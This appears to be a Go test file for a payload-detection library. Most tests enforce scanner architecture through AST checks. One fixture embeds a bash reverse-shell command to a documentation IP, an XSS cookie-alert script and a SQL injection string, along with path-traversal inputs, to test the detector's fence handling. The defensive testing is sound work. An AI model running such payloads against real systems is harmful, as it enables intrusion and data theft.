package secvec_tests

import (
	"go/ast"
	"go/parser"
	"go/token"
	"os"
	"path/filepath"
	"strings"
	"testing"

	"github.com/yaklang/minirehs/ragel"
	"github.com/yaklang/secvec"
	"github.com/yaklang/secvec/plans"
)

func TestFourteenBacktickMarkdownFenceSingleToggle(t *testing.T) {

	fence14 := strings.Repeat("`", 14)

	doc := "# Security Testing Examples\n\n" +
		"Below are common reference payloads used in the security assessment guide for the staging environment.\n" +
		"Always execute the checks strictly in the isolated lab with proper authorization.\n\n" +
		fence14 + "markdown\n" +
		"<script>alert(document.cookie)</script>\n" +
		"1' OR '1'='1\n" +
		"bash -i >& /dev/tcp/192.0.2.10/4444 0>&1\n" +
		fence14 + "\n\n" +
		"Please ensure that all input validation controls in the gateway block the examples above with zero bypasses before shipping.\n"

	for _, reader := range actionProfiles(t, secvec.PayloadActionOptions{}) {
		var xss, shell ragel.ChainProgress
		var called bool
		endCtx, err := reader.ScanFrom([]byte(doc), 0, func(a ragel.FlowActions) {
			called = true
			var ok bool
			xss, ok = a.Chain(ragel.TrackRaw, "xss_script_open")
			if !ok {
				t.Fatal("missing xss_script_open")
			}
			shell, ok = a.Chain(ragel.TrackRaw, "cmd_shell_exec")
			if !ok {
				t.Fatal("missing cmd_shell_exec")
			}
		})
		if err != nil || !called {
			t.Fatalf("action delivery failed: %v", err)
		}
		if (endCtx & ragel.CtxMarkdownFence) != 0 {
			t.Fatalf("expected CtxMarkdownFence closed after balanced 14-backtick fences, endCtx=%#x", endCtx)
		}
		if unf := xss.Unfenced; unf != 0 {
			t.Fatalf("expected 0 unfenced xssScriptOpen hits inside 14-backtick fence, got %d", unf)
		}
		if unf := shell.Unfenced; unf != 0 {
			t.Fatalf("expected 0 unfenced cmdShellExec hits inside 14-backtick fence, got %d", unf)
		}

	}
	rep := secvec.AnalyzeDocument([]byte(doc), secvec.SensitivityBalanced)
	if rep.DominantGenre == "attack" {
		t.Fatalf("expected 14-backtick fenced doc not to classify as DominantGenre=attack; report=%+v", rep)
	}
}

// Once a relative reference is invalid, later matches still belong to
// their own fence and track. Only additional reference windows are inert.
func TestRelativeReferenceGuard(t *testing.T) {
	for _, reader := range actionProfiles(t, secvec.PayloadActionOptions{InlineDecode: true}) {
		for _, tc := range []struct {
			raw               string
			start             ragel.ContextFlag
			track             ragel.TrackKind
			unfenced, invalid bool
		}{
			{"(../../images/banner.png)", 0, ragel.TrackRaw, true, false},
			{"../guide.md", 0, ragel.TrackRaw, true, true},
			{"../guide.md", ragel.CtxMarkdownFence, ragel.TrackRaw, false, true},
			{"../guide.md\n" + strings.Repeat("`", 3) + "\n../index.md", ragel.CtxMarkdownFence, ragel.TrackRaw, true, true},
			{"%2E%2E%2Fdocs%2Fguide.md", 0, ragel.TrackDecoded, true, true},
			{"%28..%2F..%2Fimages%2Fbanner.png%29", 0, ragel.TrackDecoded, true, false},
			{strings.Repeat("../", 64) + "path", 0, ragel.TrackRaw, true, true},
			{"(../docs/readme)", 0, ragel.TrackRaw, true, false},
		} {
			b := []byte(tc.raw)
			n := 0
			err := reader.ScanBatch([][]byte{b}, tc.start, func(i int, a ragel.FlowActions) {
				n++
				if i != 0 {
					t.Fatalf("unexpected index %d", i)
				}
				seen := namedFlag(t, a, tc.track, "has_dot_dot_slash")
				invalid := namedFlag(t, a, tc.track, "rel_path_invalid")
				unfenced := namedUnfenced(t, a, tc.track, "has_dot_dot_slash")
				if !seen || invalid != tc.invalid || unfenced != tc.unfenced {
					t.Fatalf("reference %q track %d start %d observed=%v invalid=%v unfenced=%v", tc.raw, tc.track, tc.start, seen, invalid, unfenced)
				}
			})
			if err != nil || n != 1 {
				t.Fatalf("batch delivery count %d: %v", n, err)
			}
		}
	}
}

// Field-name spelling, the line marker and the role share the header
// grammar. A second name switch in the dissection path would bypass the
// same identity used for trusted names and malformed fields.
func TestHTTPHeaderRoleDispatch(t *testing.T) {
	fset := token.NewFileSet()
	f, err := parser.ParseFile(fset, filepath.Join("..", "http_flow.go"), nil, 0)
	if err != nil {
		t.Fatal(err)
	}
	// One production per role, formerly counted at the three raw
	// framing calls. Those calls now constitute an extra execution.
	seen := map[string]int{"request header": 0, "request cookie": 0, "response header": 0, "response cookie": 0,
		"request delivery": 0, "response delivery": 0}
	for _, src := range plans.ParameterSources() {
		var dir string
		var head *plans.Direction
		var part ragel.FlowPart
		switch src.Kind {
		case plans.FlowRequest:
			dir, head, part = "request", plans.RequestHead(), plans.FlowCookieName
		case plans.FlowResponse:
			dir, head, part = "response", plans.ResponseHead(), plans.FlowSetCookieName
		default:
			continue
		}
		for _, p := range src.Bindings {
			switch p.Role {
			case plans.HeaderName:
				if p.Properties != head.Properties() || p.Next != plans.HeaderValue || p.Part != plans.FlowHeaderName {
					t.Fatalf("%s: header delivery lost its committed property identity", dir)
				}
				seen[dir+" header"]++
			case plans.CookieName:
				if p.Inherit != plans.HeaderName || p.Part != part || p.Next != plans.CookieValue {
					t.Fatalf("%s: cookie and physical header must use the same cursor", dir)
				}
				seen[dir+" cookie"]++
			}
		}
	}
	for _, decl := range f.Decls {
		fn, ok := decl.(*ast.FuncDecl)
		if !ok || fn.Name.Name != "dissectHTTP" {
			continue
		}
		ast.Inspect(fn.Body, func(node ast.Node) bool {
			call, ok := node.(*ast.CallExpr)
			if !ok {
				return true
			}
			switch x := call.Fun.(type) {
			case *ast.SelectorExpr:
				if chain, ok := x.X.(*ast.SelectorExpr); ok && chain.Sel.Name == "session" {
					switch x.Sel.Name {
					case "FeedIsolated":
						seen["request delivery"]++
					case "Feed":
						seen["response delivery"]++
					}
				}
				id, ok := x.X.(*ast.Ident)
				if !ok {
					return true
				}
				callName := id.Name + "." + x.Sel.Name
				switch callName {
				case "requestHead.OpenHeader", "requestHead.CloseCookie", "responseHead.SplitHeader":
					t.Errorf("%s: retired %s creates a duplicate framing site", fset.Position(call.Pos()), callName)
				}
				if callName == "requestHead.SplitHeader" {
					t.Errorf("%s: cookie and physical header must use the same cursor", fset.Position(call.Pos()))
				}
				switch id.Name {
				case "httpHeaderLines", "requestHeaderTokens", "responseHeaderTokens", "requestHTTPPlan", "responseHTTPPlan":
					t.Errorf("%s: use the header frame that owns the wire offset", fset.Position(call.Pos()))
				case "requestHeaderPlan", "responseHeaderPlan":
					if x.Sel.Name == "Prefix" || x.Sel.Name == "Split" {
						t.Errorf("%s: reuse the compiled key identity", fset.Position(call.Pos()))
					}
				}
			case *ast.Ident:
				if x.Name == "hasRawTEAnomaly" {
					t.Errorf("%s: consume the transfer-control projection", fset.Position(call.Pos()))
				}
				if x.Name == "string" && len(call.Args) == 1 {
					if key, ok := call.Args[0].(*ast.Ident); ok && key.Name == "kLow" {
						t.Errorf("%s: use the compiled role for header dispatch", fset.Position(call.Pos()))
					}
				}
			}
			return true
		})
	}
	for name, n := range seen {
		if n != 1 {
			t.Errorf("%s has %d framing sites, want one", name, n)
		}
	}
}

// A prefilter may certify a field or enqueue it unchanged. Incomplete
// speculative lanes would need a second execution on the same input.
func TestHTTPUnresolvedFieldsHaveOneExecution(t *testing.T) {
	files := token.NewFileSet()
	for _, path := range []string{"http_regions.go", "sparse_active_v042.go"} {
		f, err := parser.ParseFile(files, filepath.Join("..", path), nil, 0)
		if err != nil {
			t.Fatal(err)
		}
		ast.Inspect(f, func(n ast.Node) bool {
			if s, ok := n.(*ast.SelectorExpr); ok {
				method := s.Sel.Name
				if method == "RegionScope" || method == "MaterializeCurrent" || strings.HasPrefix(method, "Push") && strings.HasSuffix(method, "ZeroSignal") {
					t.Errorf("%s must use one complete region execution, found %s", files.Position(s.Pos()), method)
				}
			}
			return true
		})
	}
}

// Consumers of committed fields may not reconstruct the transport.
func TestHTTPCommittedFieldTransport(t *testing.T) {
	files := token.NewFileSet()
	for path, names := range map[string][]string{
		"field_reference_plan.go":       {"redirectSchemeEnd", "qualifiedRedirectHost", "cleanRedirectHost", "bareScore"},
		"rules_uri_ssrf.go":             {"authorityScores", "scoreHostNumbers", "scoreObfuscatedNumericHost", "redirectInput", "useLeadingAuthority", "project", "consume", "OnEOF"},
		"http_wire_integrity.go":        {"parseFlexibleIPv4"},
		"http_field_plan.go":            {"cookieListField", "cookieLabel", "isStrictCleanEmailAddr", "isFastZeroSignalIdentifier", "referencePage", "webPrefix"},
		"rules_launch_assembly.go":      {"commandAssembly"},
		"rules_launch_setting.go":       {"originalLaunch"},
		"rules_launch_spelling.go":      {"escapedNativeProgram"},
		"field_path_labels.go":          {"filenamePath", "hasUploadDirSegment"},
		"rules_upload_artifact.go":      {"extensionClasses", "hasTailExecExt", "hasTailPrimaryScriptExt", "tailSafeExtDot"},
		"payload_embed.go":              {"cleanNumberLiteral", "isStrictCleanNumericScalar"},
		"morpheme_detection.go":         {"captureIslands"},
		"morpheme_field.go":             {"observeScalarTransfer", "mixedToken"},
		"rules_object_template.go":      {"deserLitPreGate"},
		"payload_scalar_proof.go":       {"scalarHead", "scalarProduct", "scalarCue", "canObjectTemplatePreMask"},
		"field_literals.go":             {"objectBoundary", "marshalToken", "escapedSeparator"},
		"island_lamps_v042.go":          {"checkJSONDuplicateKeysAndDepthL2"},
		"http_obfuscated_param.go":      {"matchDirectCore", "matchMarkup", "matchKnownDatabaseSyntax", "matchShellOperands", "matchPeeledCore", "inspectParameterFacts"},
		"http_screen.go":                {"context"},
		"http_html_example.go":          {"verifiedHTMLExample"},
		"http_structure.go":             {"verifiedCaption"},
		"http_structured_doc_verify.go": {"verifiedInertXMLDocument", "verifiedInertCodeConfigSnippet"},
		"http_template_verify.go":       {"verifiedDeclarativeTemplate"},
		"http_orm_sql_field.go":         {"verifiedORMQuery"},
		"http_admission_text.go":        {"tagField", "cookieRecordField", "projectAdmission", "labelRoles", "telemetryField"},
		"plans/browser.go":              {"BrandList", "ClientBrands"},
		"http_compiled_plans.go":        {"outIsCleanClientHintBrandList"},
	} {
		f, err := parser.ParseFile(files, filepath.Join("..", path), nil, 0)
		if err != nil {
			t.Fatal(err)
		}
		for _, decl := range f.Decls {
			if fn, ok := decl.(*ast.FuncDecl); ok && (fn.Name.Name == "readView" || fn.Name.Name == "readField") && (path == "morpheme_detection.go" || path == "morpheme_field.go") {
				t.Errorf("%s: retired island reader %s", files.Position(fn.Pos()), fn.Name.Name)
			}
			if fn, ok := decl.(*ast.FuncDecl); ok && fn.Name.Name == "isStrictCleanClientHintBrandList" {
				t.Errorf("%s: retired client brand parser", files.Position(fn.Pos()))
			}
		}
		for _, name := range names {
			found := false
			for _, decl := range f.Decls {
				fn, ok := decl.(*ast.FuncDecl)
				if !ok || fn.Name.Name != name {
					continue
				}
				found = true
				if path == "morpheme_detection.go" || path == "morpheme_field.go" {
					// Match the declared fact type and reject a second input channel.
					want := "TerminalTokenFacts"
					if name == "captureIslands" {
						want = "RegionProducts"
					}
					hasFacts := false
					for _, param := range fn.Type.Params.List {
						if sel, ok := param.Type.(*ast.SelectorExpr); ok && sel.Sel.Name == want {
							hasFacts = true
						}
						ast.Inspect(param.Type, func(n ast.Node) bool {
							if x, ok := n.(*ast.Ident); ok {
								switch x.Name {
								case "string", "byte", "uint8", "RegionScope", "Scratch", "RegionOutput":
									t.Errorf("%s: island consumer accepts source access through %s", files.Position(x.Pos()), x.Name)
								}
							}
							return true
						})
					}
					if !hasFacts {
						t.Errorf("%s: %s must receive %s", files.Position(fn.Pos()), name, want)
					}
				}
				ast.Inspect(fn.Body, func(n ast.Node) bool {
					if path == "payload_scalar_proof.go" || path == "field_reference_plan.go" || path == "rules_uri_ssrf.go" || path == "http_wire_integrity.go" || path == "http_field_plan.go" || path == "payload_embed.go" || path == "rules_upload_artifact.go" || path == "field_path_labels.go" {
						switch n.(type) {
						case *ast.ForStmt, *ast.RangeStmt:
							t.Errorf("%s: field grammars belong to Minirehs", files.Position(n.Pos()))
						}
					}
					if path == "island_lamps_v042.go" {
						switch n.(type) {
						case *ast.IndexExpr, *ast.ForStmt, *ast.RangeStmt:
							t.Errorf("%s: consume scoped key facts without scanning input", files.Position(n.Pos()))
						}
					}
					call, ok := n.(*ast.CallExpr)
					if !ok {
						return true
					}
					var id string
					switch c := call.Fun.(type) {
					case *ast.Ident:
						id = c.Name
					case *ast.SelectorExpr:
						id = c.Sel.Name
					}
					switch path {
					case "rules_uri_ssrf.go", "field_reference_plan.go", "http_wire_integrity.go", "rules_upload_artifact.go", "payload_embed.go", "http_field_plan.go", "rules_object_template.go", "field_literals.go", "payload_scalar_proof.go":
						switch id {
						case "findByte", "findLastByte", "IndexByte", "LastIndexByte", "seekToken", "hasToken", "hasYsoserialFast", "hasDotMarshalLoadFast", "sliceHasPrefixASCII", "sliceHasSuffixASCII", "sliceEqualASCII":
							t.Errorf("%s: %s must use the compiled field dictionary", files.Position(n.Pos()), name)
						}
					}
					if path == "morpheme_detection.go" || path == "morpheme_field.go" {
						switch id {
						case "readView", "readField", "ReduceField", "FeedProjected", "FeedChunk", "InsertTransportBoundary", "Reset", "Finish", "ScanStream", "ScanRegion", "Raw", "RawBytes", "Bytes", "Scope", "NormBytes", "B64Bytes":
							t.Errorf("%s: field reduction belongs to Minirehs", files.Position(n.Pos()))
						}
					}
					if path == "http_obfuscated_param.go" {
						switch id {
						case "peekPeelCues", "peelBucket", "peelHit":
							t.Errorf("%s: %s must consume committed dictionary facts", files.Position(n.Pos()), name)
						case "IndexByte", "IndexAny", "Contains", "containsAnyFold", "containsMIMEFoldASCII":
							if len(call.Args) > 0 {
								if base, ok := call.Args[0].(*ast.Ident); ok && (base.Name == "b" || base.Name == "p") {
									t.Errorf("%s: repeated whole-view %s in %s", files.Position(n.Pos()), id, name)
								}
							}
						}
					}
					if path == "rules_launch_spelling.go" {
						switch id {
						case "findByte", "findLastByte", "takeOperand", "seekToken":
							t.Errorf("%s: consume the committed marker and word spans", files.Position(n.Pos()))
						}
					}
					switch id {
					case "FeedChunk", "Decode", "unhex", "singlePercentDecodeUTF8", "singlePercentDecodeKeepNul", "unescapeJSONFieldView", "decodeJSONField", "decodeSingleLayerPercentPreC99", "percentDecodePreserveCase":
						t.Errorf("%s: %s must use the committed field spelling", files.Position(n.Pos()), id)
					}
					return true
				})
			}
			if !found {
				t.Errorf("missing tracked field consumer %s in %s", name, path)
			}
		}
	}
}

// Activation in SecVec may declare the automaton or format its event
// list. The field bytes are traversed only by the Minirehs plan.
func TestIslandActivationUsesCompiledPlan(t *testing.T) {
	files := token.NewFileSet()
	f, err := parser.ParseFile(files, filepath.Join("..", "island_lamps_v042.go"), nil, 0)
	if err != nil {
		t.Fatal(err)
	}
	targets := map[string]string{"igniteL1ASCII": "buf", "igniteL1Symbols": "raw"}
	for _, decl := range f.Decls {
		fn, ok := decl.(*ast.FuncDecl)
		if !ok {
			continue
		}
		name := fn.Name.Name
		raw, ok := targets[name]
		if !ok {
			continue
		}
		delete(targets, name)
		count := 0
		ast.Inspect(fn.Body, func(n ast.Node) bool {
			switch v := n.(type) {
			case *ast.IndexExpr:
				if x, ok := v.X.(*ast.Ident); ok && x.Name == raw {
					t.Errorf("%s: activation re-reads field bytes", files.Position(n.Pos()))
				}
			case *ast.RangeStmt:
				if x, ok := v.X.(*ast.Ident); ok && x.Name == raw {
					t.Errorf("%s: activation ranges over the field", files.Position(n.Pos()))
				}
			case *ast.SelectorExpr:
				switch v.Sel.Name {
				case "Activate":
					count++
				case "Next", "Peek", "Word", "Decimal", "Horizontal", "Step", "Prefix", "Classify", "Decode", "FeedChunk", "StartSymbolWord":
					t.Errorf("%s: activation consumes tokens outside the compiled plan", files.Position(n.Pos()))
				}
			}
			return true
		})
		if count != 1 {
			t.Errorf("%s: expected one activation plan, got %d", name, count)
		}
	}
	if len(targets) > 0 {
		t.Errorf("unchecked activation entries %v", targets)
	}
}

// Expression policy consumes the declared local grammar. The field
// and component entries must not perform a second lexical pass.
func TestScriptConsumerUsesOneProjection(t *testing.T) {
	files := token.NewFileSet()
	paths := map[string]map[string]string{
		"rules_browser_script.go":    {"read": "Feed", "browserExpression": "read", "browserScriptCandidate": "", "browserFieldCandidate": ""},
		"rules_browser_component.go": {"componentHTML": "EvalComponentBytes"},
	}
	for path, entries := range paths {
		f, err := parser.ParseFile(files, filepath.Join("..", path), nil, 0)
		if err != nil {
			t.Fatal(err)
		}
		for _, decl := range f.Decls {
			fn, ok := decl.(*ast.FuncDecl)
			if !ok {
				continue
			}
			name := fn.Name.Name
			if name == "browserExprPreGate" || name == "isBrowserExprKeyword" {
				t.Errorf("unexpected additional gate %s", name)
			}
			call, active := entries[name]
			if !active {
				continue
			}
			delete(entries, name)
			visits := 0
			ast.Inspect(fn.Body, func(n ast.Node) bool {
				switch x := n.(type) {
				case *ast.ForStmt, *ast.RangeStmt:
					t.Errorf("%s: %s must consume field facts", files.Position(n.Pos()), name)
				case *ast.CallExpr:
					if sel, ok := x.Fun.(*ast.SelectorExpr); ok && sel.Sel.Name == call {
						visits++
					}
				}
				return true
			})
			if call != "" && visits != 1 {
				t.Errorf("%s: expected one %s call, got %d", name, call, visits)
			}
		}
		if len(entries) != 0 {
			t.Errorf("unverified consumers in %s: %v", path, entries)
		}
	}
}

// TestZeroImperativeStringRescans enforces at AST level that the hot payload/document
// embedding pipeline uses one merged declarative Ragel ScanStream walk with zero
// "bytes" imports, zero imperative strings rescan calls, and zero secondary ScanStream helpers.
func TestZeroImperativeStringRescans(t *testing.T) {
	// These files have no production consumers. A reintroduction must
	// fail the gate even when it avoids the old helper names.
	requireRetired(t, "http_admission.go", "http_arena_dispatch.go", "fact_fastscreen.go")
	files := []string{
		"payload_embed.go",
		"payload_field_decode.go",
		"field_projections.go", "destination_plan.go",
		"field_literals.go", "field_binding.go",
		"http_field_plan.go", "http_admission_text.go", "http_cookie_apply.go", "http_form_plan.go",
		"island_words.go",
		"island_symbols.go",
		"payload_primitives.go",
		"payload_scalar_proof.go",
		"payload_scalar_literals.go",
		"http_behavior.go",
		"http_regions.go", "field_session.go", "fact_fold.go", "fact_http_protocol.go", "fact_argument.go",
		"morpheme_field.go",
		"morpheme_detection.go",
		"document.go",
		"segmenter.go",
		"canonical.go",
		"compiled_rules.go", "http_reference_column.go", "plans/accept.go",
		"fact_actions.go", "fact_sections.go", "projection_demands.go",
		"vector_math.go", "fact_plan.go", "fact_input.go", "fact_terminal.go", "fact_project.go", "fact_cookie.go", "fact_session.go", "fact_prediction.go", "fact_scalar.go", "fact_column.go", "scalar_retention.go",
	}
	for i, name := range files {
		files[i] = filepath.Join("..", name)
	}
	files = append(files, declarationSources(t)...)
	for _, pat := range []string{"../rules_*.go", "../fact_*.go", "../projector/*.go"} {
		matches, err := filepath.Glob(pat)
		if err != nil {
			t.Fatal(err)
		}
		for _, f := range matches {
			if !strings.HasSuffix(f, "_test.go") {
				files = append(files, f)
			}
		}
	}

	bannedStringsFuncs := map[string]bool{
		"Contains":      true,
		"ContainsAny":   true,
		"ContainsRune":  true,
		"HasPrefix":     true,
		"HasSuffix":     true,
		"Index":         true,
		"IndexAny":      true,
		"IndexByte":     true,
		"IndexFunc":     true,
		"LastIndex":     true,
		"LastIndexAny":  true,
		"LastIndexByte": true,
		"LastIndexFunc": true,
		"Count":         true,
		"Trim":          true,
		"TrimLeft":      true,
		"TrimRight":     true,
		"TrimSpace":     true,
		"TrimPrefix":    true,
		"TrimSuffix":    true,
	}
	bannedHelpers := map[string]bool{
		"hasPrefixFold":                 true,
		"hasSuffixFold":                 true,
		"indexFoldASCII":                true,
		"hasFoldLiteral":                true,
		"lowerView":                     true,
		"scanTextRuleFlags":             true,
		"scanHTTPWireFlags":             true,
		"interiorTLDConfusion":          true,
		"navigationHostView":            true,
		"remoteFileInclusionProofClean": true,
		"decodePunycodeLabel":           true,
	}

	fset := token.NewFileSet()
	seen := make(map[string]bool)
	for _, fname := range files {
		if seen[fname] {
			continue
		}
		seen[fname] = true
		f, err := parser.ParseFile(fset, fname, nil, 0)
		if err != nil {
			t.Fatalf("parse %s: %v", fname, err)
		}
		for _, imp := range f.Imports {
			if strings.Trim(imp.Path.Value, `"`) == "bytes" {
				t.Errorf("%s: forbidden import \"bytes\" in single-walk pipeline", fname)
			}
		}
		ast.Inspect(f, func(n ast.Node) bool {
			if ident, ok := n.(*ast.Ident); ok {
				switch ident.Name {
				case "RegionScope", "readView", "readField", "ActionBuffer", "MarkCleanComplete", "fieldVecCache":
					t.Errorf("%s: retired field access %s", fset.Position(ident.Pos()), ident.Name)
				}
			}
			call, ok := n.(*ast.CallExpr)
			if !ok {
				return true
			}
			pos := fset.Position(call.Pos())
			switch fn := call.Fun.(type) {
			case *ast.Ident:
				if bannedHelpers[fn.Name] {
					t.Errorf("%s:%d: forbidden imperative helper call %s()", fname, pos.Line, fn.Name)
				}
			case *ast.SelectorExpr:
				if bannedHelpers[fn.Sel.Name] {
					t.Errorf("%s:%d: forbidden imperative helper call %s()", fname, pos.Line, fn.Sel.Name)
				}
				if pkg, ok := fn.X.(*ast.Ident); ok && pkg.Name == "strings" && bannedStringsFuncs[fn.Sel.Name] {
					t.Errorf("%s:%d: forbidden rescan call strings.%s()", fname, pos.Line, fn.Sel.Name)
				}
			}
			return true
		})
	}

	plan := secvec.InspectPayloadCompilation()
	if mods := plan.Modules; len(mods) != 6 {
		t.Fatalf("expected 6 merged Ragel modules, got %d (%v)", len(mods), mods)
	}
	if nProd := plan.ProductDFAs; nProd < 1 {
		t.Fatalf("expected >= 1 compiled ProductDFA, got %d", nProd)
	}
	if plan.AlwaysOn != 0 {
		t.Fatalf("expected 0 always-on Teddy patterns, got %d", plan.AlwaysOn)
	}
}

// Field-side rules receive facts. Reintroducing a local scan or fallback
// substring matcher here would undo the work sharing between consumers.
func TestCompiledFieldPlansDoNotRescan(t *testing.T) {
	requireRetired(t, "http_scalar_plan.go", "http_scalar_flow.go", "http_scalar_observer.go", "http_admission.go")
	fset := token.NewFileSet()
	for _, name := range []string{"field_literals.go", "scalar_record_plan.go", "fact_project.go", "fact_terminal.go", "fact_argument.go", "http_field_plan.go", "http_admission_text.go", "plans/cookie/plan.go", "http_cookie_apply.go", "internal/fieldplan/field_schema.go", "internal/fieldplan/http_parameter_schema.go", "http_form_plan.go", "field_projections.go", "field_binding.go", "field_name_plan.go", "http_fast_ascii.go", "destination_plan.go", "island_words.go"} {
		f, err := parser.ParseFile(fset, filepath.Join("..", name), nil, 0)
		if err != nil {
			t.Fatal(err)
		}
		for _, node := range f.Decls {
			fn, ok := node.(*ast.FuncDecl)
			if !ok || fn.Body == nil {
				continue
			}
			ast.Inspect(fn.Body, func(n ast.Node) bool {
				switch v := n.(type) {
				case *ast.ForStmt, *ast.RangeStmt:
					if rng, ok := v.(*ast.RangeStmt); ok && name == "http_admission_text.go" && fn.Name.Name == "compileAdmissionText" {
						if call, ok := rng.X.(*ast.CallExpr); ok && len(call.Args) == 0 {
							if ref, ok := call.Fun.(*ast.SelectorExpr); ok && ref.Sel.Name == "PrototypeLiterals" {
								if pkg, ok := ref.X.(*ast.Ident); ok && pkg.Name == "fieldplan" {
									break
								}
							}
						}
						if table, ok := rng.X.(*ast.Ident); ok && table.Name == "values" {
							break
						}
					}
					if rng, ok := v.(*ast.RangeStmt); ok && name == "http_form_plan.go" && fn.Name.Name == "compileFormFields" {
						if table, ok := rng.X.(*ast.Ident); ok && table.Name == "segmentByte" {
							break
						} // compile-time byte classes
					}
					pairCursor := name == "http_cookie_apply.go" && fn.Name.Name == "consumeCookiePairs" || name == "http_form_plan.go" && fn.Name.Name == "extractPairs"
					if loop, ok := v.(*ast.ForStmt); ok && pairCursor {
						if call, ok := loop.Cond.(*ast.CallExpr); ok {
							if sel, ok := call.Fun.(*ast.SelectorExpr); ok && sel.Sel.Name == "Next" {
								break // typed pair cursor, not a loop over input bytes
							}
						}
					}
					if name != "field_projections.go" || fn.Name.Name != "release" {
						t.Errorf("%s: put byte parsing in the compiled field plan", fset.Position(n.Pos()))
					}
				case *ast.CallExpr:
					var callee string
					switch c := v.Fun.(type) {
					case *ast.Ident:
						callee = c.Name
					case *ast.SelectorExpr:
						callee = c.Sel.Name
					}
					switch callee {
					case "hasToken", "otHas", "otIndexAt", "seekToken", "fastSeekFoldedVerified", "fastSeekLowerNeedle", "fastSeekTokenAnyFold", "ScanStream", "ScanRegion":
						t.Errorf("%s: %s cannot rescan a projected field", fset.Position(n.Pos()), callee)
					}
				}
				return true
			})
		}
	}
}

// Position queries on subspans must not grow local byte walkers again.
func TestLiteralQueryOwnership(t *testing.T) {
	requireRetired(t, "http_orm_sql_verify.go")
	fset := token.NewFileSet()
	for _, path := range []string{"byte_spans.go", "http_deobfuscate.go", "http_screen.go", "fact_http_protocol.go", "deser_classical.go", "http_cookie_assignment.go", "http_protocols.go", "field_binding.go", "sparse_active_v042.go", "http_behavior.go"} {
		f, err := parser.ParseFile(fset, filepath.Join("..", path), nil, 0)
		if err != nil {
			t.Fatal(err)
		}
		for _, decl := range f.Decls {
			fn, ok := decl.(*ast.FuncDecl)
			if !ok {
				continue
			}
			switch fn.Name.Name {
			case "classicalKeyMayChangeView", "fastClassicalKeyMayChangeView", "hasBeanOrBracketPrototypePath", "hasPrototypePollutionPath", "isPolymorphicTypeKeyName", "containsAnyFold", "indexFoldASCII", "indexFoldBytes", "firstByteSpan", "foldedPairStart", "fastSeekFoldedVerified", "containsScalarFold":
				t.Errorf("%s: retired literal walker %s", fset.Position(fn.Pos()), fn.Name.Name)
			case "fastSeekLowerNeedle", "fastSeekTokenAnyFold", "containsMIMEFoldASCII", "bindingOf", "binding", "hasNameToken":
				ast.Inspect(fn.Body, func(n ast.Node) bool {
					switch n.(type) {
					case *ast.ForStmt, *ast.RangeStmt:
						t.Errorf("%s: use the declared literal plan", fset.Position(n.Pos()))
					}
					return true
				})
			}
		}
	}
}

func requireRetired(t *testing.T, paths ...string) {
	t.Helper()
	for _, file := range paths {
		if _, err := os.Lstat(filepath.Join("..", file)); !os.IsNotExist(err) {
			t.Errorf("retired parser must stay out of the build: %s (stat=%v)", file, err)
		}
	}
}
